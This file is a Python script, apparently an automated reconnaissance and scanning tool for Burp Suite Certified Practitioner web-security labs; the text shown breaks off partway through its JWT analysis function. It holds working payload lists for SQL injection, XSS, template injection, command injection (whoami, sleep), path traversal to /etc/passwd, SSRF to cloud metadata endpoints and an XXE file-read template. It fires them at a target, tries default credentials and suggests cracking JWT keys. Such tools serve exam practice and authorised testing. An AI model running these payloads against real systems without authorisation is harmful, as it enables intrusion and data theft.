#!/usr/bin/env python3
import requests
import re
import sys
import time
import json
import base64
import hashlib
import urllib.parse
import argparse
from concurrent.futures import ThreadPoolExecutor, as_completed
from collections import OrderedDict
import socket
import ssl

BANNER = r"""
╔══════════════════════════════════════════════════════════════╗
║          BSCP Automated Initial Recon Script                 ║
║  Based on: 00. MASTER - BSCP Initial Testing Approach        ║
╚══════════════════════════════════════════════════════════════╝
"""

DEFAULT_CREDS = "wiener:peter"


def set_default_creds(creds):
    global DEFAULT_CREDS
    DEFAULT_CREDS = creds

DIR_PATHS = [
    "/robots.txt",
    "/sitemap.xml",
    "/.well-known/security.txt",
    "/.git/config",
    "/.git/HEAD",
    "/backup/",
    "/cgi-bin/phpinfo.php",
    "/api",
    "/api/v1",
    "/api/v2",
    "/swagger.json",
    "/swagger-ui/",
    "/openapi.json",
    "/.env",
    "/.htaccess",
    "/.htpasswd",
    "/wp-admin/",
    "/wp-login.php",
    "/administrator/",
    "/admin/",
    "/admin/login",
    "/console",
    "/graphql",
    "/graphiql",
    "/action/",
    "/debug",
    "/phpmyadmin/",
    "/server-status",
    "/server-info",
    "/.DS_Store",
    "/web.config",
    "/crossdomain.xml",
    "/clientaccesspolicy.xml",
    "/trace.axd",
    "/elmah.axd",
]

SUSPICIOUS_HEADERS = {
    "X-Cache": "Web Cache Poisoning / Deception",
    "Access-Control-Allow-Origin": "CORS Misconfiguration",
    "Access-Control-Allow-Credentials": "CORS + Cookie Theft",
    "Transfer-Encoding": "Weak Smuggling Indicator (normal in chunked responses)",
    "X-Powered-By": "Tech Stack Disclosure",
    "Server": "Server Version Disclosure",
    "X-Forwarded-For": "SSRF / Access Control Bypass",
    "X-Original-URL": "Access Control Bypass",
    "Location": "Open Redirect / SSRF",
}

SUSPICIOUS_COOKIES = {
    "JSESSIONID": "Java/Tomcat",
    "PHPSESSID": "PHP",
    "connect.sid": "Node.js/Express",
    "session": "Generic Session",
    "csrf": "CSRF Token",
    "csrfKey": "CSRF Key",
}

SESSION_COOKIE_NAMES = [
    "session",
    "sessionid",
    "JSESSIONID",
    "PHPSESSID",
    "connect.sid",
    "sid",
]

TECH_INDICATORS = {
    "Server": {
        "Apache": "Apache HTTP Server",
        "nginx": "Nginx",
        "IIS": "Microsoft IIS",
        "Express": "Node.js Express",
        "AmazonS3": "AWS S3",
        "cloudflare": "Cloudflare",
        "openresty": "OpenResty (Nginx+Lua)",
    },
    "X-Powered-By": {
        "PHP": "PHP",
        "ASP.NET": "ASP.NET",
        "Express": "Express.js",
        "Next.js": "Next.js",
    },
}

REFLECT_MARKER = "BSCP12345"

SQLI_PAYLOADS = [
    "'",
    "' AND '1'='1",
    "' AND '1'='2",
    "' OR 1=1--",
    "''",
    "' --",
    "' #",
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "<img src=1 onerror=alert(1)>",
    '"onmouseover="alert(1)',
    "'-alert(1)-'",
    "${alert(1)}",
    "{{7*7}}",
]

SSTI_PAYLOADS = [
    "${{<%[%'\"}}%\\",
    "<%= 7*7 %>",
    "{{7*7}}",
    "${7*7}",
    "#{7*7}",
    "{%7*7%}",
]

COMMAND_INJECTION_PAYLOADS = [
    "|whoami",
    "`id`",
    "$(whoami)",
    "& whoami",
    "|| ping -c 3 127.0.0.1",
    "; sleep 5",
]

PATH_TRAVERSAL_PAYLOADS = [
    "../../../etc/passwd",
    "....//....//....//etc/passwd",
    "..%252f..%252f..%252fetc/passwd",
    "/var/www/images/../../../etc/passwd",
    "..%c0%af..%c0%af..%c0%afetc/passwd",
]

SSRF_PAYLOADS = [
    "http://127.0.0.1/admin",
    "http://localhost/admin",
    "http://169.254.169.254/",
    "http://169.254.169.254/latest/meta-data/",
    "http://127.1/%2561dmin",
    "http://0x7f000001/",
    "http://0177.0.0.1/",
]

XXE_PAYLOAD_TEMPLATE = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>"""

NOSQL_PAYLOADS = [
    {"$ne": ""},
    {"$gt": ""},
    {"$regex": "admin.*"},
    {"$where": "1==1"},
]

GRAPHQL_INTROSPECTION = """{"query":"query { __schema { types { name } } }"}"""

JS_SOURCES = [
    "postMessage(",
    "window.addEventListener(",
    "window.postMessage(",
    "addEventListener('message'",
    ".origin",
    "eval(",
    "document.write(",
    "innerHTML",
    "document.domain",
    "location.hash",
    "location.search",
    "document.cookie",
    "WebSocket(",
    "__proto__",
    "Object.assign(",
]

CACHE_POISON_HEADERS = [
    "X-Forwarded-Host",
    "X-Forwarded-Scheme",
    "X-Host",
    "X-Forwarded-For",
    "X-Original-URL",
    "X-Rewrite-URL",
    "Forwarded",
]

ACCESS_CONTROL_BYPASS_HEADERS = [
    {"X-Original-URL": "/admin"},
    {"X-Rewrite-URL": "/admin"},
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Custom-IP-Authorization": "127.0.0.1"},
    {"X-Forwarded-For": "localhost"},
    {"X-Client-IP": "127.0.0.1"},
    {"X-Real-IP": "127.0.0.1"},
    {"True-Client-IP": "127.0.0.1"},
]


class Color:
    RED = "\033[91m"
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    BLUE = "\033[94m"
    MAGENTA = "\033[95m"
    CYAN = "\033[96m"
    BOLD = "\033[1m"
    DIM = "\033[2m"
    RESET = "\033[0m"


def c(color, text):
    return f"{color}{text}{Color.RESET}"


def section(title):
    print(f"\n{c(Color.BOLD, Color.CYAN)}{'='*60}")
    print(f"  {title}")
    print(f"{'='*60}{Color.RESET}")


def finding(severity, msg):
    colors = {
        "CRITICAL": Color.RED,
        "HIGH": Color.RED,
        "MEDIUM": Color.YELLOW,
        "LOW": Color.BLUE,
        "INFO": Color.GREEN,
    }
    col = colors.get(severity, Color.RESET)
    print(f"  [{c(col, severity)}] {msg}")


class ReconSession:
    def __init__(self, target_url):
        self.target = target_url.rstrip("/")
        self.session = requests.Session()
        self.session.headers.update({"User-Agent": "BSCP-Recon/1.0"})
        self.findings = []
        self.tech_stack = {}
        self.endpoints = []
        self.params = []
        self.forms = []
        self.js_urls = []
        self.cookies = {}
        self.logged_in = False

    def add_finding(self, severity, category, detail):
        self.findings.append({
            "severity": severity,
            "category": category,
            "detail": detail,
        })
        finding(severity, f"[{category}] {detail}")

    def get(self, path, **kwargs):
        url = f"{self.target}{path}"
        try:
            return self.session.get(url, timeout=10, allow_redirects=False, **kwargs)
        except requests.exceptions.RequestException:
            return None

    def post(self, path, **kwargs):
        url = f"{self.target}{path}"
        try:
            return self.session.post(url, timeout=10, allow_redirects=False, **kwargs)
        except requests.exceptions.RequestException:
            return None


def phase0_check_connection(recon):
    section("PHASE 0: Connection & Baseline")
    res = recon.get("")
    if res is None:
        print(c(Color.RED, "  [FATAL] Cannot connect to target"))
        sys.exit(1)
    print(f"  Target: {recon.target}")
    print(f"  Status: {c(Color.GREEN, str(res.status_code))}")
    print(f"  Response Length: {len(res.text)} bytes")
    recon.add_finding("INFO", "CONNECTIVITY", f"Target reachable - HTTP {res.status_code}")
    return res


def phase1_1_discover_paths(recon):
    section("PHASE 1.1: Directory & File Discovery")
    print(f"  Probing {len(DIR_PATHS)} common paths...")

    def probe(path):
        res = recon.get(path)
        if res is not None:
            return path, res.status_code, len(res.text)
        return path, 0, 0

    results = []
    with ThreadPoolExecutor(max_workers=10) as pool:
        futures = {pool.submit(probe, p): p for p in DIR_PATHS}
        for f in as_completed(futures):
            results.append(f.result())

    found = []
    for path, status, length in sorted(results, key=lambda x: x[0]):
        if status in (200, 301, 302, 403, 401):
            marker = ""
            sev = "INFO"
            if status in (403, 401):
                marker = c(Color.YELLOW, " [AUTH REQUIRED]")
                sev = "MEDIUM"
            elif status == 200:
                marker = c(Color.GREEN, " [ACCESSIBLE]")
                if path in ("/.env", "/.git/config", "/.git/HEAD", "/.htpasswd"):
                    sev = "CRITICAL"
                    marker = c(Color.RED, " [SENSITIVE!]")
            print(f"  {path:<40} {status} {length:>8}b{marker}")
            if status == 200:
                found.append(path)
                recon.endpoints.append(path)
                if sev != "INFO":
                    recon.add_finding(sev, "EXPOSURE", f"Sensitive path accessible: {path}")

    if "/robots.txt" in found:
        res = recon.get("/robots.txt")
        disallowed = re.findall(r'Disallow:\s*(.+)', res.text)
        if disallowed:
            print(f"\n  Disallowed entries in robots.txt:")
            for d in disallowed:
                print(f"    - {d}")
                recon.endpoints.append(d.strip())
                recon.add_finding("LOW", "ROBOTS", f"Disallowed path: {d.strip()}")

    print(f"\n  Total accessible paths: {c(Color.GREEN, str(len(found)))}")


def phase1_2_identify_tech_stack(recon, baseline_res):
    section("PHASE 1.2: Tech Stack Identification")
    headers = baseline_res.headers

    for header_name, indicators in TECH_INDICATORS.items():
        val = headers.get(header_name, "")
        if val:
            for keyword, tech in indicators.items():
                if keyword.lower() in val.lower():
                    print(f"  {header_name}: {val} → {c(Color.YELLOW, tech)}")
                    recon.tech_stack[header_name] = tech
                    recon.add_finding("INFO", "TECH", f"{header_name} reveals: {tech}")

    for cookie_name, tech in SUSPICIOUS_COOKIES.items():
        if cookie_name in baseline_res.cookies:
            val = baseline_res.cookies[cookie_name]
            print(f"  Cookie {cookie_name}={val[:20]}... → {c(Color.YELLOW, tech)}")
            recon.tech_stack["Cookie-" + cookie_name] = tech
            recon.add_finding("INFO", "TECH", f"Cookie {cookie_name} reveals: {tech}")

    if "Set-Cookie" in headers:
        set_cookie = headers["Set-Cookie"]
        if "SameSite=None" in set_cookie:
            recon.add_finding("MEDIUM", "CSRF", "Cookie with SameSite=None - CSRF vector")
        if "HttpOnly" not in set_cookie and any(s in set_cookie.lower() for s in SESSION_COOKIE_NAMES):
            recon.add_finding("MEDIUM", "XSS", "Session cookie missing HttpOnly flag")
        if "Secure" not in set_cookie and any(s in set_cookie.lower() for s in SESSION_COOKIE_NAMES):
            recon.add_finding("MEDIUM", "INFO", "Session cookie missing Secure flag")

    res = recon.get("")
    error_patterns = [
        (r'<title>.*Exception.*</title>', "Exception error page"),
        (r'StackTrace|stack trace', "Stack trace"),
        (r'PDOException|mysql_|pg_query', "Database error"),
        (r'TemplateSyntaxError|jinja2', "Jinja2 (Python SSTI)"),
        (r'ERB|ActionView', "ERB (Ruby SSTI)"),
        (r'java\.\w+Exception', "Java exception"),
        (r'ASP\.NET|ViewState', "ASP.NET"),
    ]
    for pattern, label in error_patterns:
        if re.search(pattern, res.text, re.IGNORECASE):
            print(f"  Error pattern found: {c(Color.YELLOW, label)}")
            recon.tech_stack["ErrorPage"] = label
            recon.add_finding("INFO", "TECH", f"Error page reveals: {label}")

    url_patterns = [
        ("/api/", "REST API"),
        ("/graphql", "GraphQL API"),
        ("/action/", "Struts Framework"),
        ("/wp-", "WordPress"),
        ("/phpmyadmin", "phpMyAdmin"),
    ]
    res_text = res.text
    for pattern, label in url_patterns:
        if pattern in res_text:
            print(f"  URL pattern found: {c(Color.YELLOW, label)}")
            recon.tech_stack["URLPattern"] = label
            recon.add_finding("INFO", "TECH", f"URL pattern reveals: {label}")

    if not recon.tech_stack:
        print("  No distinct tech indicators found in initial response")


def phase1_3_map_application(recon):
    section("PHASE 1.3: Application Mapping")
    res = recon.get("")
    if res is None:
        return

    links = set(re.findall(r'href=["\'](/[^"\']+)["\']', res.text))
    forms = re.findall(r'<form[^>]*>(.*?)</form>', res.text, re.DOTALL | re.IGNORECASE)

    interesting_keywords = {
        "login": "Login",
        "register": "Registration",
        "signup": "Registration",
        "search": "Search",
        "upload": "File Upload",
        "admin": "Admin Panel",
        "comment": "Comment Section",
        "review": "Review Section",
        "post": "Blog Post",
        "profile": "User Profile",
        "account": "Account Management",
        "api": "API Endpoint",
        "cart": "Shopping Cart",
        "checkout": "Checkout",
        "password": "Password Reset",
        "forgot": "Password Recovery",
        "graphql": "GraphQL",
        "websocket": "WebSocket",
        "chat": "Chat/LLM",
    }

    print("  Discovered links:")
    for link in sorted(links):
        for kw, label in interesting_keywords.items():
            if kw in link.lower():
                print(f"    {link} → {c(Color.YELLOW, label)}")
                recon.endpoints.append(link)
                recon.add_finding("INFO", "ENDPOINT", f"Interesting link: {link} [{label}]")
                break

    print(f"\n  Forms found: {len(forms)}")
    for i, form in enumerate(forms):
        action = re.search(r'action=["\']([^"\']*)["\']', form)
        method = re.search(r'method=["\']([^"\']*)["\']', form, re.IGNORECASE)
        inputs = re.findall(r'<input[^>]*name=["\']([^"\']+)["\']', form)
        action_val = action.group(1) if action else "?"
        method_val = method.group(1).upper() if method else "GET"
        print(f"    Form {i+1}: {method_val} {action_val} params={inputs}")
        recon.forms.append({"action": action_val, "method": method_val, "inputs": inputs})

    js_links = set(re.findall(r'src=["\']([^"\']*\.js[^"\']*)["\']', res.text))
    inline_js = re.findall(r'<script[^>]*>(.*?)</script>', res.text, re.DOTALL)

    print(f"\n  External JS files: {len(js_links)}")
    for js_link in js_links:
        full_url = js_link if js_link.startswith("http") else f"{recon.target}{js_link}"
        recon.js_urls.append(full_url)
        print(f"    {js_link}")

    print(f"  Inline scripts: {len(inline_js)}")
    all_js = " ".join(inline_js)
    for func in JS_SOURCES:
        if func in all_js:
            label = "DOM XSS" if func in ("postMessage(", "window.addEventListener(", "addEventListener('message'") else \
                    "Prototype Pollution" if func in ("__proto__", "Object.assign(") else \
                    "Cookie Access" if func == "document.cookie" else \
                    "Dangerous Sink"
            recon.add_finding("MEDIUM", label, f"JS source found: {func}")

    for js_url in list(recon.js_urls)[:5]:
        try:
            js_res = recon.session.get(js_url, timeout=10)
            for func in JS_SOURCES:
                if func in js_res.text:
                    label = "DOM XSS" if func in ("postMessage(", "window.addEventListener(") else \
                            "Prototype Pollution" if func in ("__proto__",) else "Interesting JS"
                    recon.add_finding("MEDIUM", label, f"External JS source: {func} in {js_url}")
        except requests.exceptions.RequestException:
            pass


def phase1_4_analyze_response_headers(recon, res):
    section("PHASE 1.4: Response Header Analysis")
    if res is None:
        return

    print("  Response Headers:")
    for name, value in res.headers.items():
        if name in SUSPICIOUS_HEADERS:
            print(f"    {c(Color.RED, name)}: {value} → {SUSPICIOUS_HEADERS[name]}")
            recon.add_finding("MEDIUM", name, f"{name}: {value} - {SUSPICIOUS_HEADERS[name]}")
        elif name in ("Content-Type", "Content-Length", "Set-Cookie", "Content-Encoding"):
            print(f"    {c(Color.BLUE, name)}: {value[:80]}")

    if "X-Cache" in res.headers:
        cache_val = res.headers["X-Cache"]
        if "hit" in cache_val.lower():
            recon.add_finding("HIGH", "CACHE", f"X-Cache: {cache_val} - Caching active")

    if "Access-Control-Allow-Origin" in res.headers:
        cao = res.headers["Access-Control-Allow-Origin"]
        if cao == "*" or cao == recon.target:
            recon.add_finding("HIGH", "CORS", f"ACAO: {cao} - Potential CORS misconfig")

    if "Content-Type" in res.headers:
        ct = res.headers["Content-Type"]
        if "text/html" in ct and res.text.strip().startswith("{"):
            recon.add_finding("MEDIUM", "XSS/SSTI", "HTML Content-Type with JSON body")


def phase2_1_test_input_reflection(recon):
    section("PHASE 2.1: Input Reflection Testing")
    test_marker = REFLECT_MARKER
    test_endpoints = []

    if recon.forms:
        for form in recon.forms:
            if form["action"]:
                test_endpoints.append((form["action"], form["method"], form["inputs"]))

    common_params = ["search", "q", "query", "keyword", "name", "id", "page", "category", "tag", "username", "email", "comment", "message", "url", "redirect", "next", "return", "returnTo"]

    for param in common_params:
        res = recon.get(f"/?{param}={test_marker}")
        if res and test_marker in res.text:
            print(f"  {c(Color.GREEN, 'REFLECTED')} param '{param}' in query string")
            recon.params.append({"param": param, "location": "query", "reflected": True})
            recon.add_finding("HIGH", "REFLECTION", f"Input reflected via param: {param}")

    res = recon.get(f"/?search={test_marker}")
    if res and test_marker in res.text:
        print(f"  {c(Color.GREEN, 'REFLECTED')} input via /?search=")
        recon.add_finding("HIGH", "REFLECTION", "Input reflected via search parameter")

    res = recon.get("/filter?category=test")
    if res and res.status_code == 200:
        print(f"  {c(Color.GREEN, 'FOUND')} Filter/category endpoint")
        recon.add_finding("INFO", "ENDPOINT", "Filter endpoint available")
        res = recon.get(f"/filter?category={test_marker}")
        if res and test_marker in res.text:
            print(f"  {c(Color.GREEN, 'REFLECTED')} input via /filter?category=")
            recon.add_finding("HIGH", "REFLECTION", "Input reflected via category parameter")


def phase2_2_test_sqli(recon):
    section("PHASE 2.2: SQL Injection Detection")
    test_endpoint = None
    for ep in ["/filter?category=Gifts", "/?search=test", "/login"]:
        res = recon.get(ep if ep.startswith("/?") else ep)
        if res and res.status_code in (200, 302):
            test_endpoint = ep
            break

    if not test_endpoint:
        print("  No suitable endpoint found for SQLi testing")
        return

    print(f"  Testing endpoint: {test_endpoint}")

    for payload in SQLI_PAYLOADS:
        if "category" in test_endpoint:
            url = f"/filter?category=Gifts{payload}"
        elif "search" in test_endpoint:
            url = f"/?search=test{payload}"
        else:
            continue

        res = recon.get(url)
        if res is None:
            continue

        sql_errors = [
            "SQL syntax", "mysql_", "PDOException", "pg_query",
            "ORA-01756", "SQLSTATE", "Microsoft OLE DB",
            "Unclosed quotation mark", "syntax error",
            "sql_error", "mysqli_", "SQL Error",
        ]

        for err in sql_errors:
            if err.lower() in res.text.lower():
                recon.add_finding("CRITICAL", "SQLI", f"SQL error with payload: {payload} → {err}")
                break

    print("  Testing time-based (5s delay)...")
    time_payloads = [
        ("MySQL", "' AND SLEEP(5)--"),
        ("PostgreSQL", "'||pg_sleep(5)--"),
        ("MSSQL", "; WAITFOR DELAY '0:0:5'--"),
    ]

    for db_type, payload in time_payloads:
        if "category" in test_endpoint:
            url = f"/filter?category=Gifts{payload}"
        else:
            url = f"/?search=test{payload}"

        start = time.time()
        res = recon.get(url)
        elapsed = time.time() - start

        if elapsed >= 4.5:
            recon.add_finding("CRITICAL", "SQLI", f"Time-based SQLi ({db_type}): {payload} → {elapsed:.1f}s delay")
        else:
            print(f"    {db_type}: {elapsed:.1f}s (no delay)")


def phase2_3_test_xss(recon):
    section("PHASE 2.3: Cross-Site Scripting (XSS)")
    reflected_params = [p for p in recon.params if p.get("reflected")]

    if not reflected_params:
        print("  Testing common params for XSS...")
        for param in ["search", "q", "query", "name", "comment", "message"]:
            for payload in XSS_PAYLOADS[:3]:
                res = recon.get(f"/?{param}={urllib.parse.quote(payload)}")
                if res and payload in res.text:
                    recon.add_finding("HIGH", "XSS", f"XSS reflection in param '{param}': {payload[:30]}")
                    break
    else:
        for param_info in reflected_params:
            param = param_info["param"]
            for payload in XSS_PAYLOADS[:3]:
                encoded = urllib.parse.quote(payload)
                res = recon.get(f"/?{param}={encoded}")
                if res and payload in res.text:
                    recon.add_finding("HIGH", "XSS", f"XSS in reflected param '{param}': {payload[:30]}")
                    break

    res = recon.get("/post?postId=1")
    if res and res.status_code == 200:
        if "comment" in res.text.lower() or "<textarea" in res.text.lower():
            print("  Comment function available - potential stored XSS")
            recon.add_finding("INFO", "XSS", "Comment submission available - test for stored XSS")


def phase2_4_test_command_injection(recon):
    section("PHASE 2.4: Command Injection")
    print("  Testing time-based command injection...")

    cmd_payloads_timed = [
        ("; sleep 5", 5),
        ("| sleep 5", 5),
        ("& sleep 5", 5),
        ("`sleep 5`", 5),
        ("$(sleep 5)", 5),
    ]

    for param in ["search", "q", "name", "host", "ip", "domain", "file", "path"]:
        for payload, expected_delay in cmd_payloads_timed:
            start = time.time()
            res = recon.get(f"/?{param}={urllib.parse.quote(payload)}")
            elapsed = time.time() - start

            if elapsed >= expected_delay - 0.5:
                recon.add_finding("CRITICAL", "CMDI", f"Time-based cmd injection in '{param}': {payload}")
                break


def phase2_5_test_ssrf(recon):
    section("PHASE 2.5: SSRF Detection")
    print("  Scanning HTML for params with URL values...")

    pages_to_scan = ["", "/admin", "/login", "/api"]
    discovered_params = set()

    url_value_pattern = re.compile(
        r'[?&]([a-zA-Z_]\w*)=https?://[^\s&"\']+',
        re.IGNORECASE
    )

    for page in pages_to_scan:
        res = recon.get(page)
        if res is None:
            continue
        for match in url_value_pattern.finditer(res.text):
            discovered_params.add(match.group(1))

    # Fallback params if nothing discovered from HTML
    fallback_params = ["url", "path", "dest", "redirect", "uri", "link", "src",
                       "target", "rurl", "next", "return", "api", "callback",
                       "feed", "img", "image", "file", "proxy", "fetch", "stockApi"]

    all_params = sorted(discovered_params) if discovered_params else fallback_params
    print(f"  Discovered {len(discovered_params)} URL-valued params "
          f"(testing {len(all_params)} total)")
    if discovered_params:
        print(f"  Params: {', '.join(sorted(discovered_params))}")

    for param in all_params:
        for ssrf_url in SSRF_PAYLOADS[:3]:
            res = recon.get(f"/?{param}={urllib.parse.quote(ssrf_url, safe='')}")
            if res:
                if "admin" in res.text.lower() and "interface" in res.text.lower():
                    recon.add_finding("CRITICAL", "SSRF",
                                      f"SSRF via '{param}': {ssrf_url}")
                    break

    for header_name in ["X-Forwarded-Host", "X-Host", "X-Forwarded-For"]:
        try:
            res = recon.get("", headers={header_name: "bscp-collaborator-test.burpcollaborator.net"})
            if res and "burpcollaborator" in res.text:
                recon.add_finding("HIGH", "SSRF", f"SSRF via header {header_name}")
        except Exception:
            pass

    print("  [Note] Use Burp Collaborator Everywhere for blind SSRF detection")


def phase2_6_test_xxe(recon):
    section("PHASE 2.6: XXE Detection")
    print("  Checking if endpoints accept XML...")

    xml_accepting = []
    for ep in ["/", "/api", "/login", "/action/"]:
        try:
            res = recon.session.post(
                f"{recon.target}{ep}",
                data='{"test":1}',
                headers={"Content-Type": "application/xml"},
                timeout=5
            )
            if res and ("xml" in res.text.lower() or "entity" in res.text.lower() or "DOCTYPE" in res.text.lower()):
                xml_accepting.append(ep)
                recon.add_finding("HIGH", "XXE", f"Endpoint accepts XML: {ep}")
        except Exception:
            pass

        try:
            res = recon.session.post(
                f"{recon.target}{ep}",
                data=XXE_PAYLOAD_TEMPLATE,
                headers={"Content-Type": "application/xml"},
                timeout=5
            )
            if res and "root:" in res.text:
                recon.add_finding("CRITICAL", "XXE", f"XXE file read at {ep}: /etc/passwd exposed")
        except Exception:
            pass

    if not xml_accepting:
        print("  No XML-accepting endpoints found in quick test")
        print("  [Note] Check manually for SOAP endpoints, Content-Type: text/xml")


def phase2_7_test_ssti(recon):
    section("PHASE 2.7: SSTI Detection")
    reflected_params = [p for p in recon.params if p.get("reflected")]

    test_params = [p["param"] for p in reflected_params] if reflected_params else ["search", "q", "name", "template"]

    for param in test_params:
        for payload in SSTI_PAYLOADS:
            encoded = urllib.parse.quote(payload)
            res = recon.get(f"/?{param}={encoded}")
            if res:
                if "49" in res.text:
                    recon.add_finding("HIGH", "SSTI", f"SSTI confirmed in '{param}': {payload} → 49")
                    break
                if "internal" in res.text.lower() or "template" in res.text.lower() or "error" in res.text.lower():
                    if any(c in res.text for c in ["Template", "render", "jinja", "ERB"]):
                        recon.add_finding("MEDIUM", "SSTI", f"SSTI error in '{param}': {payload}")
                        break


def phase2_8_test_path_traversal(recon):
    section("PHASE 2.8: Path Traversal (Deep Discovery)")
    print("  Scanning HTML for file-valued parameters...")

    pages_to_scan = ["", "/admin", "/login", "/api"]
    discovered = []  # list of (path, param_name)

    exts = (r'png|jpg|jpeg|jpng|gif|bmp|svg|ico|txt|php|phtml|pdf|doc|docx|xls|xlsx|'
            r'zip|tar|gz|rar|7z|html|htm|js|css|xml|json|md|tmp|log|ini|conf|cfg|bak|'
            r'old|swp|inc|dat|db|sql|asp|aspx|jsp|rb|py|pl|cgi|shtml|fla|swf|wav|mp3|'
            r'mp4|avi|mov|ttf|otf|woff|eot|crt|pem|key|csv')

    # Pattern 1: HTML attribute with query string — href/src="path?param=word.ext"
    url_qs_pat = re.compile(
        r'''(?:src|href|action|data|poster|background|formaction)\s*=\s*["']?([^\s"'>]+?)'''
        r'\?([a-zA-Z_]\w*)=[a-zA-Z0-9._-]+\.(?:''' + exts + r')',
        re.IGNORECASE
    )

    # Pattern 2: standalone query string — ?param=word.ext or &param=word.ext
    qs_pat = re.compile(r'[?&]([a-zA-Z_]\w*)=[a-zA-Z0-9._-]+\.(?:' + exts + r')', re.IGNORECASE)

    # Pattern 3: HTML attribute — attr=word.ext (attr preceded by space/quote)
    attr_pat = re.compile(r'(?<=[\s"\'])([a-zA-Z_]\w*)=[a-zA-Z0-9_]+\.(?:' + exts + r')', re.IGNORECASE)

    for page in pages_to_scan:
        res = recon.get(page)
        if res is None:
            continue
        # Pattern 1: full URL + param in HTML attributes
        for m in url_qs_pat.finditer(res.text):
            discovered.append((m.group(1), m.group(2)))
        # Pattern 2: bare query-string params (use page as base path)
        for m in qs_pat.finditer(res.text):
            discovered.append((page, m.group(1)))
        # Pattern 3: attribute-only params (use page as base path)
        for m in attr_pat.finditer(res.text):
            discovered.append((page, m.group(1)))

    # Deduplicate by (path, param)
    unique = list(set(discovered))
    param_names = {p for _, p in unique}

    # Add static fallback params mapped to "/" if not already discovered
    fallback_params = {"file", "path", "dir", "folder", "image", "img", "src",
                       "download", "doc", "page", "include", "template", "view",
                       "show", "action", "load", "read", "open", "url", "data",
                       "filename"}
    for p in fallback_params:
        if p not in param_names:
            unique.append(("/", p))

    print(f"  Discovered {len(param_names)} file-valued params across "
          f"{len(unique)} (path, param) pairs")

    if param_names:
        print(f"  Params: {', '.join(sorted(param_names))}")

    for base_path, param in unique:
        for payload in PATH_TRAVERSAL_PAYLOADS[:2]:
            url_path = base_path if base_path.startswith("/") else f"/{base_path}"
            test_url = f"{url_path}?{param}={urllib.parse.quote(payload)}"
            res = recon.get(test_url)
            if res and "root:x:0:0" in res.text:
                recon.add_finding("CRITICAL", "PATH_TRAVERSAL",
                                  f"Path traversal in '{param}' at {url_path}: {payload}")
                break
            if res and ("No such file" in res.text or "not found" in res.text.lower()):
                print(f"  '{param}' at {url_path} — file not found (possible traversal vector)")


def try_default_login(recon):
    section("EARLY LOGIN — Default Credential Check")
    print(f"  Attempting login with: {c(Color.BOLD, DEFAULT_CREDS)}")

    res = recon.get("/my-account")
    if res is None:
        print("  /my-account not accessible — skipping early login")
        recon.logged_in = False
        return False

    if res.status_code == 200:
        print(f"  {c(Color.GREEN, 'Already logged in (session active)')}")
        recon.logged_in = True
        analyze_login_cookies(recon, res)
        return True

    if res.status_code == 302:
        loc = res.headers.get("Location", "")
        print(f"  /my-account redirects to: {c(Color.YELLOW, loc)}")

        if "/login" == loc:
            print(f"  → Standard login form — trying default creds")
            res = recon.get(loc)
            if res is None or res.status_code != 200:
                print(f"  {loc} not accessible — skipping login attempt")
                recon.logged_in = False
                return False

            csrf_match = re.search(r'name="csrf["\s]+value="([^"]+)"', res.text)
            if not csrf_match:
                csrf_match = re.search(r'value="([^"]+)"[^>]*name="csrf"', res.text)
            csrf_token = csrf_match.group(1) if csrf_match else ""

            username, password = DEFAULT_CREDS.split(":")
            data = {
                "csrf": csrf_token,
                "username": username,
                "password": password,
            }
            login_res = recon.post(loc, data=data)

            if login_res and login_res.status_code == 302:
                print(f"  {c(Color.GREEN, 'Default credentials work:')} {DEFAULT_CREDS}")
                recon.add_finding("HIGH", "AUTH", f"Default credentials valid: {DEFAULT_CREDS}")
                recon.logged_in = True
                analyze_login_cookies(recon, login_res)
                return True
            else:
                print(f"  Default credentials ({DEFAULT_CREDS}): Failed")
                recon.logged_in = False
                return False

        else:
            print(f"  {c(Color.YELLOW, '→ Non-login redirect — unusual auth flow')}")
            recon.add_finding("MEDIUM", "OAUTH", f"/my-account → {loc} — non-standard redirect (OAuth/SSO?)")
            recon.logged_in = False
            return False

    print(f"  /my-account returned {res.status_code} — skipping early login")
    recon.logged_in = False
    return False


def analyze_login_cookies(recon, login_res):
    section("LOGIN COOKIE & JWT ANALYSIS")

    if login_res is None or login_res.status_code not in (200, 302):
        print("  Login did not succeed — skipping cookie analysis")
        return

    print(f"  {c(Color.GREEN, 'Logged in as')} {DEFAULT_CREDS}")
    print(f"\n  Response cookies from login:")
    for cookie in recon.session.cookies:
        cookie_name = cookie.name if hasattr(cookie, 'name') else str(cookie)
        cookie_value = cookie.value if hasattr(cookie, 'value') else str(cookie)
        print(f"    {c(Color.YELLOW, cookie_name)} = {cookie_value[:80]}{'...' if len(cookie_value) > 80 else ''}")
        recon.cookies[cookie_name] = cookie_value

    if login_res and "Set-Cookie" in login_res.headers:
        print(f"\n  Set-Cookie headers in login response:")
        set_cookie_raw = login_res.headers.get("Set-Cookie", "")
        for part in set_cookie_raw.split(","):
            part = part.strip()
            if "=" in part:
                name_val = part.split(";", 1)[0]
                print(f"    {c(Color.CYAN, name_val.split('=')[0])} = {name_val.split('=', 1)[1][:80]}")

    for cookie in recon.session.cookies:
        cookie_name = cookie.name if hasattr(cookie, 'name') else str(cookie)
        cookie_value = cookie.value if hasattr(cookie, 'value') else str(cookie)

        parts = cookie_value.split(".")
        if len(parts) == 3 and all(len(p) > 0 for p in parts):
            print(f"\n  {c(Color.RED, 'JWT DETECTED')} in cookie '{cookie_name}':")
            try:
                header_b64 = parts[0]
                header_b64 += "=" * (-len(header_b64) % 4)
                header_json = base64.b64decode(header_b64)
                header = json.loads(header_json)
                print(f"    Header: {c(Color.MAGENTA, json.dumps(header))}")
            except Exception:
                print(f"    Header: {c(Color.RED, '(decode failed)')}")

            try:
                payload_b64 = parts[1]
                payload_b64 += "=" * (-len(payload_b64) % 4)
                payload_json = base64.b64decode(payload_b64)
                payload = json.loads(payload_json)
                print(f"    Payload: {c(Color.GREEN, json.dumps(payload))}")

                alg = header.get("alg", "") if 'header' in dir() else ""
                if alg == "none":
                    recon.add_finding("CRITICAL", "JWT", f"JWT alg=none in cookie '{cookie_name}'")
                if alg in ("HS256", "HS384", "HS512"):
                    print(f"    {c(Color.YELLOW, '→ Symmetric HMAC — try weak key (hashcat -m 16500)')}")
                    recon.add_finding("MEDIUM", "JWT", f"JWT with {alg} — test weak key cracking")
